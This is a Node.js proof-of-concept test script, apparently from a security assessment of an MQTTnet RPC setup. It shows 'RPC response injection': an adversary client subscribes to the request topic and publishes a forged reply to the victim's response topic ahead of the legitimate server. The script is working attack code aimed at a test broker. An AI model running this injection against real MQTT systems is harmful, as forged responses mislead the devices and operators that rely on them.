#!/usr/bin/env node
// Representative dynamic test for F7: RPC response injection in an MQTTnet
// request/response setup. The broker is external; only the wire interaction is
// modeled here. Precondition: the caller accepts a response by response topic.

const mqtt = require('mqtt');

const BROKER = process.env.MQTT_URL || 'mqtt://localhost:1883';
const REQUEST_TOPIC = process.env.RPC_REQUEST_TOPIC || 'rpc/request';
const suffix = Math.random().toString(36).slice(2, 6);
const VICTIM_ID = `victim-${suffix}`;
const RESPONSE_TOPIC = `rpc/response/${VICTIM_ID}`;

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

async function connect(options) {
  const client = mqtt.connect(BROKER, { reconnectPeriod: 0, ...options });
  await new Promise((resolve, reject) => {
    client.once('connect', resolve);
    client.once('error', reject);
  });
  return client;
}

async function main() {
  console.log('F7 representative test: RPC response injection');
  console.log('Broker:', BROKER);

  const adversary = await connect({ clientId: `adversary-${suffix}`, clean: true });
  await new Promise((resolve) => adversary.subscribe(REQUEST_TOPIC, { qos: 1 }, resolve));

  const victim = await connect({ clientId: VICTIM_ID, clean: true });
  let received = null;
  victim.on('message', (topic, payload) => {
    if (topic === RESPONSE_TOPIC) received = payload.toString();
  });
  await new Promise((resolve) => victim.subscribe(RESPONSE_TOPIC, { qos: 1 }, resolve));

  const server = await connect({ clientId: `rpc-server-${suffix}`, clean: true });
  await new Promise((resolve) => server.subscribe(REQUEST_TOPIC, { qos: 1 }, resolve));

  adversary.on('message', (topic, payload) => {
    if (topic !== REQUEST_TOPIC) return;
    adversary.publish(RESPONSE_TOPIC, `FORGED:${payload.toString()}`);
  });
  server.on('message', () => {
    setTimeout(() => server.publish(RESPONSE_TOPIC, 'LEGITIMATE'), 1200);
  });

  victim.publish(REQUEST_TOPIC, 'GET_TEMPERATURE');
  await sleep(2000);

  console.log('Response observed by caller:', received || '(none)');
  const confirmed = Boolean(received && received.startsWith('FORGED:'));
  console.log(confirmed ? 'CONFIRMED: the caller accepted a response from the adversary.' : 'NOT_REPRODUCED.');
  process.exitCode = confirmed ? 0 : 1;
  adversary.end(true);
  victim.end(true);
  server.end(true);
}

main().catch((err) => {
  console.error(err.message);
  process.exitCode = 1;
});
